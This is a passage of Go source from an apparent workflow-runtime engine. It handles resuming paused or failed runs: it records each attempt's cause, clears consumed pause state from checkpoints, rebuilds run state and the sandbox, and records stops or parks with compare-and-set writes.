	}
	e.stampEffectiveBudget(ctx, runID)
	out := make(map[string]any, len(data)+2)
	for key, value := range data {
		out[key] = value
	}
	if e.resumeReceiptID != "" {
		out["receipt_id"] = e.resumeReceiptID
	}
	// The cause travels on the event, and into the attempt it opens
	// (recordAttempt): no reader rebuilds it from the stream (ADR-184).
	if e.resumeCause != "" {
		cause.Kind = e.resumeCause
		if !pauseKind(cause.Kind) {
			// A capacity retry, a recovery or a failure the trigger names
			// closes no pause: nothing was waited for.
			cause.PausedAt = nil
		}
	}
	cause.Warm = e.inPlace != nil
	causeData, err := attemptCauseData(cause)
	if err != nil {
		return err
	}
	out[resumeCauseKey] = causeData
	// The attempt's cause is the producer's, never the copy the event data
	// carries: that one is scrubbed on its way out (a node or interaction id
	// may hold a registered value), and a durable record keeps the real one.
	e.pendingAttemptCause = &cause
	defer func() { e.pendingAttemptCause = nil }()
	return e.emit(ctx, runID, store.EventRunResumed, "", e.inPlaceResumedData(out))
}

// resumeCauseKey is the run_resumed data key that carries the resume's
// store.AttemptCause.
const resumeCauseKey = "cause"

// answerCause is the cause of a resume a human answer drives at cp's gate.
// A parallel checkpoint is anchored on its router for the resume; the gate
// the human answers is its pending node (Checkpoint.PausedNodeID).
func answerCause(cp *store.Checkpoint) store.AttemptCause {
	c := store.AttemptCause{Kind: store.AttemptResumedAfterAnswer}
	if cp != nil {
		c.NodeID, c.InteractionID, c.PausedAt = cp.PausedNodeID(), cp.InteractionID, cp.PausedAt
	}
	return c
}

// failureResumeCause is the cause of a resume claimed from status: an
// operator's pause or cancel, or a failure. A run claimed queued was
// flipped there by its trigger (named reports that one names the cause,
// WithResumeCause); without one it reads as a failure resume.
func failureResumeCause(status store.RunStatus, cp *store.Checkpoint, named bool) store.AttemptCause {
	c := store.AttemptCause{Kind: store.AttemptResumedAfterFailure}
	if status.IsOperatorStopped() {
		c.Kind = store.AttemptOperatorResume
	}
	// A claim from an operator's pause or cancel closes a gap the pause
	// timed. A claim from queued keeps the pause's time for its trigger,
	// whose name markResumed applies: an operator resume keeps it, any other
	// kind drops it. A failure's gap is not a pause's: nothing was waited for.
	if cp != nil && (status.IsOperatorStopped() || (status.IsQueued() && named)) {
		c.PausedAt = cp.PausedAt
	}
	return c
}

// pauseKind reports whether an attempt of kind closes a pause, the only
// causes that carry one's time: a human's answer, an operator's resume.
func pauseKind(kind store.AttemptCauseKind) bool {
	return kind == store.AttemptResumedAfterAnswer || kind == store.AttemptOperatorResume
}

// consumePauseTime clears the pause's time off the persisted checkpoint
// right after a resume claim, as consumePausePointer clears its pointer: the
// attempt the claim opens closes that pause. Left in place, a stop that
// writes no checkpoint of its own before the next node does (a sandbox start
// that parks, an orphan sweep, a status-only cancel) would hand the closed
// pause to the next attempt's cause, durably. The caller's cp loses it too,
// so a park that writes cp back cannot restore it.
func (e *Engine) consumePauseTime(ctx context.Context, r *store.Run, cp *store.Checkpoint) error {
	if cp == nil {
		return nil
	}
	// A pause an older engine wrote names no visit: the claim names it.
	visit := gateInteraction(cp)
	if !carriesPauseTime(cp) && visit == cp.VisitInteractionID {
		return nil
	}
	consumed := withoutPauseTime(*cp)
	consumed.VisitInteractionID = visit
	saveCtx, saveDone := outlastStop(ctx)
	defer saveDone()
	err := e.saveOwnedCheckpoint(saveCtx, r.ID, &consumed)
	if err != nil && !errors.Is(err, errCorrectionOwnershipLost) {
		err = e.saveOwnedCheckpoint(saveCtx, r.ID, &consumed)
	}
	if errors.Is(err, errCorrectionOwnershipLost) {
		return err
	}
	if err != nil && e.logger != nil {
		e.logger.Error("resume %s: could not clear the consumed pause time — a later park may hand it to the next attempt's cause: %v", r.ID, err)
	}
	r.Checkpoint = &consumed
	*cp = withoutPauseTime(*cp)
	return nil
}

// carriesPauseTime reports whether cp holds the time of a pause: its own,
// or a fan-out's pending gate's.
func carriesPauseTime(cp *store.Checkpoint) bool {
	return cp != nil && (cp.PausedAt != nil || (cp.Parallel != nil && cp.Parallel.PendingPausedAt != nil))
}

// withoutPauseTime is cp without the time of the pause a claim closes: its
// own, and a fan-out's pending gate's — which every sibling's checkpoint
// write copies back (applyPendingPause) until the gate pauses again. The
// parallel snapshot is copied, never written in place.
func withoutPauseTime(cp store.Checkpoint) store.Checkpoint {
	cp.PausedAt = nil
	if cp.Parallel != nil && cp.Parallel.PendingPausedAt != nil {
		p := cloneParallelCheckpoint(cp.Parallel)
		p.PendingPausedAt = nil
		cp.Parallel = p
	}
	return cp
}

// consumePausePointer clears the interaction evidence off the persisted
// checkpoint right after a resume claim. The checkpoint survives the
// running claim (ADR-095: a status transition never destroys it), so
// leaving the evidence in place would hand a STALE InteractionID to
// Resume's `queued` router after a later park (drain, orphan sweep): that
// re-entry would route back into the pause path and overwrite the
// operator's recorded answers with the retry's empty ones — silently
// crossing the human gate. With the pointer cleared, a park inside this
// window resumes through resumeFromFailure anchored on cp.NodeID: the
// gate re-pauses and re-asks, answers intact. The pause's time goes with
// its pointer (consumePauseTime says why).
func (e *Engine) consumePausePointer(ctx context.Context, r *store.Run, cp *store.Checkpoint) error {
	if cp == nil || (cp.InteractionID == "" && len(cp.InteractionQuestions) == 0 && !carriesPauseTime(cp)) {
		return nil
	}
	if err := e.saveClaimedCheckpoint(ctx, r, cp, fmt.Sprintf("could not clear the consumed pause pointer — a later park may replay interaction %q over the operator's answers", cp.InteractionID)); err != nil {
		return err
	}
	// The resumed fan-out's state is rebuilt from cp: its pending gate's time
	// goes, or the siblings' writes put it back.
	if cp.Parallel != nil && cp.Parallel.PendingPausedAt != nil {
		*cp = withoutPauseTime(*cp)
	}
	return nil
}

// saveClaimedCheckpoint persists cp on a run this engine has claimed, its
// pause pointer and time consumed, and aligns r with what is persisted — so
// a future SaveRun(r) on the path cannot resurrect them. The caller's cp
// keeps its pointer: the delegate-pause and review-gate paths still read its
// InteractionID in memory. One retry, then said with what the failure leaves
// (failure): aborting here would wedge a run already claimed running.
func (e *Engine) saveClaimedCheckpoint(ctx context.Context, r *store.Run, cp *store.Checkpoint, failure string) error {
	consumed := withoutPauseTime(*cp)
	consumed.VisitInteractionID = gateInteraction(cp)
	consumed.InteractionID = ""
	consumed.InteractionQuestions = nil
	consumed.RecoveryPause = false
	consumed.RecoveryCode = ""
	saveCtx, saveDone := outlastStop(ctx)
	defer saveDone()
	err := e.saveOwnedCheckpoint(saveCtx, r.ID, &consumed)
	if err != nil && !errors.Is(err, errCorrectionOwnershipLost) {
		err = e.saveOwnedCheckpoint(saveCtx, r.ID, &consumed)
	}
	if errors.Is(err, errCorrectionOwnershipLost) {
		// The answer it carries is on record: a hand-over keeps it.
		correctionExecutionFromContext(ctx).handover.cp = &consumed
		return err
	}
	if err != nil && e.logger != nil {
		e.logger.Error("resume %s: %s: %v", r.ID, failure, err)
	}
	r.Checkpoint = &consumed
	return nil
}

// seedRepoRootForResume fills e.repoRoot from the run record when it has
// not been restored yet, through the same resolver restoreRunEnv applies
// later (runRepoRoot: the recorded baseline, else derived from the
// workspace). Callers that need a repo-aware answer BEFORE restoreRunEnv
// runs — the sandbox forecast behind attachmentPath — must call this
// first; it is a no-op once the value is set.
func (e *Engine) seedRepoRootForResume(r *store.Run) {
	if e == nil || e.repoRoot != "" || r == nil {
		return
	}
	e.repoRoot = runRepoRoot(r, e.workDir)
}

// resumeRebuildState restores the per-run environment, re-mirrors bundle
// skills, re-bootstraps the sandbox, and rebuilds the in-memory runState
// from the checkpoint. Shared by resumeFromPause and resumeReviewGate —
// both resume a paused run and must reconstruct identical execution state.
//
// Returns the runState plus a sandbox-cleanup func the caller MUST defer.
// On a sandbox-start failure it persists failed_resumable (PRESERVING the
// rich checkpoint so the next resume doesn't restart from entry) and
// returns the error with a nil runState and a no-op cleanup.
func (e *Engine) resumeRebuildState(ctx context.Context, r *store.Run, cp *store.Checkpoint, outputs map[string]map[string]any, artifactVersions map[string]int, artifactRevisions map[string]store.ArtifactRevisionRef, artifactOwners map[string]string, artifacts map[string]map[string]any) (*runState, func(), error) {
	runID := r.ID
	humanNodeID := cp.NodeID

	// Clone (not alias) the counter maps: the engine mutates them in place
	// during the resumed run, so aliasing r.Checkpoint's maps would race a
	// concurrent HTTP read of the run pointer. cloneMap(nil) returns nil,
	// so fall back to a fresh map — a nil map would crash selectEdgeRS the
	// first time it does `rs.loopCounters[X]++`.
	loopCounters := cloneMap(cp.LoopCounters)
	if loopCounters == nil {
		loopCounters = make(map[string]int)
	}
	roundRobinCounters := cloneMap(cp.RoundRobinCounters)
	if roundRobinCounters == nil {
		roundRobinCounters = make(map[string]int)
	}

	// Restore the per-run env (workDir + executor wiring) before the
	// runState is built so re-resolved vars use the right PROJECT_DIR.
	// See restoreRunEnv for the rationale; in particular cp.Vars is
	// NOT used as the source of truth — re-resolving from r.Inputs
	// ensures any post-launch engine fix (env-expansion, new var
	// defaults) applies on resume too.
	e.restoreRunEnv(ctx, r)

	// Re-mirror bundle skills on resume so a `.botz` upgrade between
	// the original launch and the resume picks up the new skill bodies
	// inside <workDir>/.claude/skills/. Without this, an agent inside
	// a resumed paused run reads the v0.1.0 skill content even though
	// the host has v0.2.0 — the marker file logic preserves any user
	// customisation. See F-RT-7.
	e.defaultWorkDir()
	// The mirror pass carries the workspace handle every write below goes
	// through — one open per sequence, LOCAL, never an Engine field (see
	// runPersistWorkspace). Opened from the run's trust.
	pass, perr := newMirrorPass(e.workDir, e.trust)
	if perr != nil {
		return nil, nil, fmt.Errorf("runtime: open workspace handle (resume): %w", perr)
	}
	defer pass.Close()
	if err := ClearMirroredTierMarkers(e.workDir, pass, e.logger); err != nil {
		return nil, nil, fmt.Errorf("runtime: workspace mirror layout (resume): %w", err)
	}
	ownedSkills, err := mirrorBundleSkills(e.workDir, e.bundle, pass, e.logger)
	if err != nil {
		return nil, nil, fmt.Errorf("runtime: bundle skills (resume): %w", err)
	}
	e.defaultWorkDir()
	ownedPluginSkills, pluginsComplete, err := mirrorPluginContributions(e.workDir, e.contributions, e.contributionsUnresolved, pass, e.logger)
	if err != nil {
		if e.logger != nil {
			e.logger.Warn("runtime: plugin contributions (resume): %v", err)
		}
		return nil, nil, fmt.Errorf("runtime: plugin contributions (resume): %w", err)
	}
	ownedSkills = append(ownedSkills, ownedPluginSkills...)
	injectedHooks, hooksComplete, hooksErr := mergePluginHooks(e.workDir, pass, e.logger)
	if hooksErr != nil && e.logger != nil {
		e.logger.Warn("runtime: plugin hooks (resume): %v", hooksErr)
	}
	e.pushInjectedHooks(injectedHooks)
	// Re-apply the preset's "## Focus" bias + skill hints on resume so a
	// paused run that resumes keeps running as the selected sous-bot. I/O
	// errors on the library mirror stay FATAL — same doctrine as launch:
	// a resume of a run whose DSL declares `skills: [x]` cannot silently
	// proceed without x.
	ownedLibrarySkills, libraryComplete, libraryErr := e.applyLibrarySkills(pass)
	if libraryErr != nil {
		return nil, nil, fmt.Errorf("runtime: library skills (resume): %w", libraryErr)
	}
	e.applyMirroredSkills(append(ownedSkills, ownedLibrarySkills...), pass)
	// Three preconditions gate the pruner on resume too (launch site has
	// the same rationale): I/O clean, plugin+hooks+library complete (the
	// hooks flag carries the `.claude` symlink veto, #2061), this is
	// NOT a child subbot (one its parent did not declare `isolated:` runs
	// in that parent's workspace; no child prunes either way).
	if pluginsComplete && hooksComplete && libraryComplete && e.parentRunID == "" {
		pruneWorkspaceMirror(e.workDir, pass, r.Worktree, e.logger)
	} else if e.logger != nil {
		e.logger.Debug("runtime: skipping orphan prune (pause resume) — child or incomplete mirror")
	}
	e.applyPresetFocus()

	// Re-bootstrap the sandbox container (see resumeFromFailure for the
	// rationale — same lifecycle issue applies here: the original Run()
	// deferred shutdown when it exited to pause, so e.sandbox is nil
	// on resume and tool nodes downstream of the human would fall back
	// to host execution).
	repoRoot := runRepoRoot(r, e.workDir)
	sandboxCleanup, sbErr := e.startSandbox(ctx, runID, repoRoot, resolveWorktreeGitDir(repoRoot, r.WorkDir), r.Inputs)
	if sbErr != nil {
		return nil, nil, e.parkResumeSandboxFailure(ctx, runID, r.Checkpoint, humanNodeID, sbErr)
	}
	// An adopted sandbox (ADR-183) still holds the scratch: nothing to restore.
	if !e.sandboxAdopted {
		if rsErr := e.restoreBankedScratch(ctx, runID); rsErr != nil {
			sandboxCleanup()
			return nil, nil, e.parkResumeSandboxFailure(ctx, runID, r.Checkpoint, humanNodeID, rsErr)
		}
	}
	e.recordPendingForsake(ctx, runID)

	e.resourcesReady()
	rs, err := e.startRunState(ctx, r, r.Inputs)
	if err != nil {
		sandboxCleanup()
		return nil, nil, resumeStep("read the run's vars", err)
	}
	rs.codemodeState = e.bindCodemodeState(ctx, r)
	rs.gateVisit = gateVisit{nodeID: cp.NodeID, interactionID: gateInteraction(cp)}
	// Attachments are otherwise loaded only by runInitState, on the LAUNCH
	// path — leaving {{attachments.<name>}} unresolvable for every node a
	// resumed run executes. That is fatal for a gate upload, which by
	// construction exists only after a resume, and silently degrades
	// launch-time attachments on any resumed run. Loaded here, after
	// startSandbox, so attachmentPath reads the settled sandbox state.
	rs.attachments = e.loadAttachmentInfos(ctx, runID)
	rs.outputs = outputs
	rs.artifactRevisions = artifactRevisions
	rs.artifactOwners = artifactOwners
	rs.artifacts = artifacts
	rs.loopCounters = loopCounters
	rs.roundRobinCounters = roundRobinCounters
	rs.artifactVersions = artifactVersions
	rs.nodeAttempts = restoreNodeAttempts(cp.NodeAttempts)
	rs.nodeFailureStreaks = restoreNodeFailureStreaks(cp.NodeFailureStreaks)
	rs.nodeSessions = cloneNodeSessions(cp.NodeSessions)
	if rs.nodeSessions == nil {
		rs.nodeSessions = make(map[string]store.NodeSessionSlot)
	}
	rs.sessionLedger = restoreSessionLedger(cp.SessionLedger)
	rs.pauseSessionRef = cp.BackendSessionStateRef
	if cp.Parallel != nil {
		rs.parallel = newParallelExecutionState(cp.Parallel)
	}
	restoreLoopSnapshots(rs, cp)
	if err := e.restoreCheckpointBudget(rs, cp); err != nil {
		// The sandbox this resume started, or adopted (ADR-183), goes down
		// with it: nobody else will tear it down.
		sandboxCleanup()
		return nil, nil, err
	}
	restoreSelectedIncoming(rs, cp)
	restoreRunEvents(rs, cp)
	// Do not EvictRun here: pause-resume must keep in-process claw
	// message history (evictRunSessions already skips ErrRunPaused).
	// Re-apply live-steering grants (bump_loop / raise_budget) persisted
	// on the run record, so a bumped ceiling survives the resume.
	e.applySteeringState(rs, r)

	// Push the freshly-resolved vars into the executor so substitutions
	// in tool commands and prompt templates see the same map the engine
	// just built — and, with them, the scratch read roots THIS resume's
	// startSandbox just pinned: a banked-and-restored scratch (ADR-106)
	// must stay readable by the resumed node's agents (#2650, #2869).
	e.pushExecutorVars(ctx, runID, rs.vars)

	// This runState came from a RESUME, so its first workspace boundary
	// closes the window in which the run was stopped. An empty
	// lastWorkspaceSnapshot is NOT proof of that on its own: two mid-run
	// paths clear it too (after every special dispatch, and after a
	// failed capture), and with a colliding loop-iteration label either
	// would otherwise mint a spurious `resume:` boundary and launder real
	// production out of a rewind's scope.
	rs.resumed = true

	return rs, sandboxCleanup, nil
}

// parkResumeSandboxFailure records a sandbox-start failure met on a
// resume arm — the one place both arms (pause, failure) write it, so a
// resumed run's park cannot drift from a launched run's.
//
// The run stays RESUMABLE whatever the cause: a stale container, a
// docker hiccup, an image-pull race clear from the operator's side, and
// a terminal `failed` would force a fresh launch that loses every
// committed node. The rich checkpoint is PRESERVED (outputs, loop
// counters, artifact versions) — a NodeID-only stub would wipe
// everything the bot accumulated and restart the next resume from the
// entry; fallbackNode only serves a run that never earned one.
//
// The cause is TYPED through the classification the launch path uses
// (setupFailureStatus), so the runner's retry lane reads a resumed run
// exactly as a launched one: a sandbox phase timeout lands as
// SANDBOX_SETUP_TIMEOUT (a redelivery to a fresh pod routinely clears
// the stall), a pod the cluster had no room for as SANDBOX_CAPACITY, a
// drain as INTERRUPTED, the run's deadline as TIMEOUT. Every write is
// loud on failure: a park that does not land leaves the run `running`
// until the orphan reconcile catches it, and that must be said, not
// swallowed.
//
// A STOP — the run's context ended: an operator's cancel, a drain, the
// deadline — is recorded as the status alone, compare-and-set from
// `running`, the node loop's shape for a cancel: the claim and the pause
// consumption already persisted the checkpoint, and a document another
// writer moved since (the publisher's cancel with the operator's reason, a
// drain's verdict, a run queued again) keeps what that writer recorded. A
// cancel also saves cp first. A live-context failure is the sandbox's own:
// parked failed_resumable with cp, compare-and-set from `running` as well
// (writeResumableParkIf), never over a document another writer moved; its
// terminal fallback likewise. While the engine holds the run's execution
// grant every one of these writes also expects the grant's epoch, so a
// successor that acquired the run after this engine's lease lapsed keeps its
// document (recordStopIf). A write that declines announces nothing and fires
// no hook, and the error handed back is the one the DOCUMENT's outcome maps
// to (declinedStopErr), as the launch path's markFailedBestEffort returns it.
//
// ONE read of the run's context decides the arm. A failure read under a
// live context is classified on a context that can no longer end
// (context.WithoutCancel), so a stop that lands after that read leaves it
// the sandbox's own and takes the live park, never the stop arm with an
// outcome decided live — a terminal `failed` compare-and-set over a run the
// park keeps resumable. A stop seen at that read is classified on the ended
// context, whose Err and Cause no longer change.
//
// The writes ride a DETACHED, bounded context: on the stop arms the run
// ctx is the very ctx that was just cancelled, and a store that honours
// it (Mongo) would refuse every write — the run would read `running`
// forever with the park logged as "context canceled". Same convention as
// the node loop's handleContextDoneWithCheckpoint and the launch path's
// markFailedBestEffort.
//
// The returned error is what the runner classifies, so it carries the
// same sentinel the status carries — ErrRunCancelled for an operator
// cancel (acked, never redelivered), ErrRunInterrupted for a drain
// (naked, exempt from the DLQ park), TIMEOUT for the deadline, the
// driver's own sandbox.ErrPhaseTimeout for a stall and
// sandbox.ErrCapacity for a pod that never got placed (both naked with a
// delay) — the same mapping setupErrFrom applies to markFailedBestEffort's
// decision on the launch path. A bare wrap would read as a generic
// failure: an operator cancel burning a delivery, a drain parked on the
// DLQ.
func (e *Engine) parkResumeSandboxFailure(ctx context.Context, runID string, cp *store.Checkpoint, fallbackNode string, sbErr error) error {
	if isRunValueFormatRefusal(sbErr) || errors.Is(sbErr, errCorrectionOwnershipLost) {
		return sbErr
	}
	if cp == nil {
		cp = &store.Checkpoint{NodeID: fallbackNode}
	}
	stopped := ctx.Err() != nil
	classificationCtx := ctx
	if !stopped {
		classificationCtx = context.WithoutCancel(ctx)
	}
	status, msg, code := setupFailureStatus(classificationCtx, "sandbox start", sbErr)
	// The failure's remedy goes on the document and on run_failed — for the
	// scratch's refusal, which only the restore finds, the consent that
	// clears it.
	remedy := setupFailureRemedy(sbErr, code)
	writeCtx, cancelWrite := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
	defer cancelWrite()
	returned := sandboxStartErr(status, code, sbErr)
	running := []store.RunStatus{store.RunStatusRunning}
	if stopped {
		if status == store.RunStatusCancelled {
			if err := e.saveOwnedCheckpoint(writeCtx, runID, cp); err != nil {
				if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
					return err
				}
				if e.logger != nil {
					e.logger.Warn("runtime: resume: save checkpoint on cancel during sandbox start for run %s: %v", runID, err)
				}
			}
		}
		changed, err := e.recordStopIf(writeCtx, runID, status, remedy.Annotate(msg), code, running)
		if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
			return err
		}
		switch {
		case err != nil:
			if e.logger != nil {
				e.logger.Warn("runtime: resume: could not record the stop during sandbox start for run %s as %s: %v — run left non-terminal", runID, status, err)
			}
			return fmt.Errorf("runtime: persist sandbox stop for run %s: %w", runID, err)
		case changed:
			// Only when THIS write landed: a declined CAS means a peer
			// already recorded the stop and emitted for it. The event
			// first: the hook shares this write budget.
			e.announceSetupOutcome(writeCtx, runID, "sandbox start", status, msg, code, remedy, returned)
			return returned
		}
		return e.declinedStopErr(writeCtx, runID, "sandbox start", status, fmt.Errorf("sandbox start: %w", sbErr), returned)
	}
	parked, err := e.writeResumableParkIf(writeCtx, runID, cp, remedy.Annotate(msg), code)
	if isRunValueFormatRefusal(err) || errors.Is(err, errCorrectionOwnershipLost) {
		return err
	}
	switch {
	case err == nil && parked:
		// The event first: the hook shares this write budget, and a slow
		// hold must not cost the run its run_failed event. It names the
		// status the park wrote, failed_resumable, whatever the
		// classification would have called the cause on a launch.
		e.announceSetupOutcome(writeCtx, runID, "sandbox start", store.RunStatusFailedResumable, msg, code, remedy, returned)
		return returned
	case err == nil:
		return e.declinedStopErr(writeCtx, runID, "sandbox start", store.RunStatusFailedResumable, fmt.Errorf("sandbox start: %w", sbErr), returned)
	}
	// Fall back to a plain terminal status so the run does not linger as
	// `running` — compare-and-set from `running`, as the park was. On its OWN
	// short budget: the park's budget is what a wedged store has just
	// consumed, and a fallback sharing it would be dead code on exactly the
	// timeout it exists for. If THAT fails too the run is stuck non-terminal
	// until the runner's redelivery adopts the `running` doc under the lock,
	// so say so.
	fbCtx, cancelFb := context.WithTimeout(context.WithoutCancel(ctx), resumeParkFallbackBudget)
	defer cancelFb()
	changed, uerr := e.recordStopIf(fbCtx, runID, store.RunStatusFailed, remedy.Annotate(msg), code, running)
	if isRunValueFormatRefusal(uerr) || errors.Is(uerr, errCorrectionOwnershipLost) {
		return uerr
	}
	switch {
	case uerr != nil:
		if e.logger != nil {
			e.logger.Warn("runtime: resume: could not finalize run %s after sandbox failure (park: %v; terminal fallback: %v) — run left non-terminal", runID, err, uerr)
		}
		// Nothing terminal was recorded: an event claiming otherwise
		// would be the only thing on the timeline, and false.
		return fmt.Errorf("runtime: persist sandbox stop for run %s: %w", runID, errors.Join(err, uerr))
	case changed:
		// The fallback landed a TERMINAL failed, not the park the status
		// line promised — say that, not `status`. The status write can
		// consume its budget even when it lands, so the timeline gets a
		// fresh budget after that confirmed write.
		emitCtx, cancelEmit := context.WithTimeout(context.WithoutCancel(ctx), resumeParkFallbackBudget)
		defer cancelEmit()
		e.announceSetupOutcome(emitCtx, runID, "sandbox start", store.RunStatusFailed, msg, code, remedy, returned)
		return returned
	}
	return e.declinedStopErr(fbCtx, runID, "sandbox start", store.RunStatusFailed, fmt.Errorf("sandbox start: %w", sbErr), returned)
}

// declinedStopErr is what a stop or a park between the claim and the first
// node hands back when its compare-and-set of status declined: another
// writer recorded the run first, so the run keeps that writer's record, the
// declined write announces nothing and fires no hook, and the error is the
// one the DOCUMENT's outcome maps to (stopOutcomeOf, over cause) —
// ErrRunCancelled for the publisher's cancel, which the runner acks;
// ErrRunInterrupted for a drain's verdict, which it re-offers; the ownership
// loss for a run a newer execution holds. The nominal cloud cancel is this
// shape: the publisher CASes the doc to `cancelled` with the operator's
// reason BEFORE the cancel subject reaches this engine, so the decline is
// expected and the recorded reason stands. Anything else that moved the doc
// is worth a look. phase names the step that declined; status is what it
// meant to record. A document that cannot be re-read leaves returned, the
// step's own decision.
func (e *Engine) declinedStopErr(ctx context.Context, runID, phase string, status store.RunStatus, cause, returned error) error {
	_, cur, lerr := store.LoadRunWithValueFormat(ctx, e.store, runID)
	if isRunValueFormatRefusal(lerr) || errors.Is(lerr, errCorrectionOwnershipLost) {
		return lerr
	}
	switch {
	case lerr != nil || cur == nil:
		if e.logger != nil {
			e.logger.Warn("runtime: %s outcome for run %s not recorded — the doc had already left `running`, and re-reading it failed (%v)", phase, runID, lerr)
		}
		return returned
	case cur.Status == status:
		if e.logger != nil {
			e.logger.Info("runtime: %s outcome for run %s already recorded as %s (%q) — keeping that reason", phase, runID, cur.Status, cur.Error)
		}
	case cur.Status == store.RunStatusRunning:
		if e.logger != nil {
			e.logger.Warn("runtime: %s outcome for run %s not recorded as %s — a newer execution holds the run `running` (another writer acquired it first; its document stands)", phase, runID, status)
		}
	default:
		if e.logger != nil {
			e.logger.Warn("runtime: %s outcome for run %s not recorded as %s — the doc had already left `running` for %s (another writer recorded first; that status stands)", phase, runID, status, cur.Status)
		}
	}
	return stopOutcomeOf(ctx, cur, cause)
}

// recordResumeStop is the one place a resume records a stop that reached it
// after its claim and that no step recorded: ResumeWithHostInputs hands it
// the result every resume arm returns. The stop is recorded when err is
// non-nil, the resume's context has ended, and this attempt's claim landed
// (landResumeClaim) — before the claim the run is not this attempt's to
// write, and another attempt may hold it `running`. Nor is it once a
// successor took this attempt's approval claim (ErrResumeSuperseded, which
// the claim's own writers return): the `running` document is the
// successor's, and an engine without an execution grant has no epoch to
// tell it from its own. A live-context failure is the step's own to report:
// the runner's redelivery adopts a `running` document, a terminal record
// here would end a run it could recover.
//
// The record is the status alone, compare-and-set from `running` and, while
// the engine holds the run's execution grant, from its epoch (recordStopIf):
// the claim and the pause consumption already persisted the checkpoint, and
// an outcome the node loop, a park (parkResumeSandboxFailure, the pause
// handoff's), a peer (the publisher's cancel, a drain's verdict, a run
// queued again) or a successor's execution recorded first stands. The outcome is setupFailureStatus's, the launch
// setup's: an operator's cancel ends the run cancelled, a drain
// failed_resumable INTERRUPTED, the deadline failed_resumable TIMEOUT —
// resumable, so the next resume restarts where the checkpoint points. The
// phase is the step's (resumeStep), else "resume". The writes ride a
// detached, bounded context, three tries as markFailedBestEffort makes.
//
// A refusal the arm's run state latched — the restore of a checkpoint
// counter no booking could have written — travels with the arm's error
// (carryRunState) and is read through the latch's own rule
// (resumeStopRefusal): a drain, the deadline or a branch cancel the fan-out
// sent ends the run failed_resumable SPEND_REFUSED instead, with the
// refusal's remedy, as the node loop's context stop does
// (refusalOutranksStop); a redelivery or an auto-resume never passes it. The
// record is the status alone, as every stop's: a refused checkpoint counter
// stays on the checkpoint the claim persisted, and the next resume refuses it
// again at its first transition, which writes it back as 0. An operator's
// cancel stays theirs, recorded cancelled; an undecided remote effect keeps
// its own record.
//
// The error handed back is the recorded outcome's (setupErrFrom), the
// refusal itself when the record is the refusal's; without a record, the
// arm's own error, the run state it carried left behind (splitArmResult). On
// a declined CAS an error that is the stop's bare context failure
// (simpleContextCause) — nothing classified it — takes the outcome the
// DOCUMENT records (stopOutcomeOf), as markFailedBestEffort hands it back on
// the launch path, and the refusal when the document records SPEND_REFUSED;
// any other error is what its recorder returned and stays as is.
func (e *Engine) recordResumeStop(ctx context.Context, runID string, err error) error {
	claimed := e.resumeClaimLanded
	e.resumeClaimLanded = false
	arm, err := splitArmResult(err)
	if err == nil || ctx.Err() == nil || !claimed {
		return err
	}
	if store.IsValueFormatRefusal(err) {
		return err
	}
	if errors.Is(err, errCorrectionOwnershipLost) || errors.Is(err, ErrResumeSuperseded) {
		return e.cancelBehindRefusal(ctx, runID, err)
	}
	phase := "resume"
	var step *resumeStepError
	if errors.As(err, &step) {
		phase = step.phase
	}
	status, msg, code := setupFailureStatus(ctx, phase, err)
	remedy := setupFailureRemedy(err, code)
	returned := setupErrFrom(status, code, err)
	refusal := resumeStopRefusal(arm, msg)
	var werr error
	for attempt, delay := 0, 500*time.Millisecond; attempt < 3; attempt, delay = attempt+1, delay*4 {
		if attempt > 0 {
			time.Sleep(delay)
		}
		if out, done := e.writeResumeStop(ctx, runID, phase, status, msg, code, remedy, err, returned, refusal, &werr); done {
			return out
		}
		if isRunValueFormatRefusal(werr) || errors.Is(werr, errCorrectionOwnershipLost) {
			return werr
		}
	}
	if e.logger != nil {
		e.logger.Warn("runtime: resume: could not record the stop of run %s during %s after 3 attempts: %v (cause: %v) — the run stays running until the orphan reconcile catches it", runID, phase, werr, err)
	}
	return fmt.Errorf("runtime: persist resume stop for run %s: %w", runID, werr)
}

// cancelBehindRefusal is the refusal a write past a stop of ctx met, unless
// that stop is a cancel and the run reads cancelled: the publisher recorded the
// operator's cancel before it reached the engine, and the resume hands it back,
// as a stop that declined does (stopOutcomeOf).
func (e *Engine) cancelBehindRefusal(ctx context.Context, runID string, refusal error) error {
	if code, _ := claimedStop(ctx, ""); code != store.FailureCancelled {
		return refusal
	}
	readCtx, cancel := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
	defer cancel()
	cur, err := e.readOwnRun(readCtx, runID)
	if err != nil || cur == nil || cur.Status != store.RunStatusCancelled {
		return refusal
	}
	return stopOutcomeOf(readCtx, cur, errors.New(refusal.Error()))
}

// writeResumeStop is one try of recordResumeStop's write, on its own
// detached budget. done reports that the try settled the outcome — the CAS
// landed or declined — and out is the error to return; *werr holds the
// store's error of a try that did not settle. status, msg, code, remedy and
// returned are the stop's own record; refusal is the latched refusal the
// arm's error carried (resumeStopRefusal), nil when none. A stop the refusal
// outranks (refusalOutranksStop) records the refusal instead, and a decline
// over a document that records SPEND_REFUSED hands the refusal back.
func (e *Engine) writeResumeStop(ctx context.Context, runID, phase string, status store.RunStatus, msg string, code store.FailureCode, remedy Remedy, cause, returned error, refusal *RuntimeError, werr *error) (out error, done bool) {
	if refusal != nil && refusalOutranksStop(ctx.Err(), context.Cause(ctx)) {
		status, msg, code = store.RunStatusFailedResumable, refusal.Message, ErrCodeSpendRefused
		remedy, returned = RemedyOf(refusal), refusal
	}
	writeCtx, cancel := context.WithTimeout(context.WithoutCancel(ctx), resumeParkWriteBudget)
	defer cancel()
	changed, err := e.recordStopIf(writeCtx, runID, status, remedy.Annotate(msg), code,
		[]store.RunStatus{store.RunStatusRunning})
	if err != nil {
		*werr = err
		return nil, false
	}
	if changed {
		// The event first: the hook shares this write budget.
		e.announceSetupOutcome(writeCtx, runID, phase, status, msg, code, remedy, returned)
		return returned, true
	}
	if !simpleContextCause(cause, ctx.Err()) {
		return cause, true
	}
	_, cur, lerr := store.LoadRunWithValueFormat(writeCtx, e.store, runID)
	if isRunValueFormatRefusal(lerr) || errors.Is(lerr, errCorrectionOwnershipLost) {
		return lerr, true
	}
	if lerr != nil || cur == nil {
		if lerr != nil {
			return fmt.Errorf("runtime: read declined resume stop for run %s: %w", runID, lerr), true
		}
		return fmt.Errorf("runtime: read declined resume stop for run %s: %w", runID, store.ErrRunNotFound), true
	}
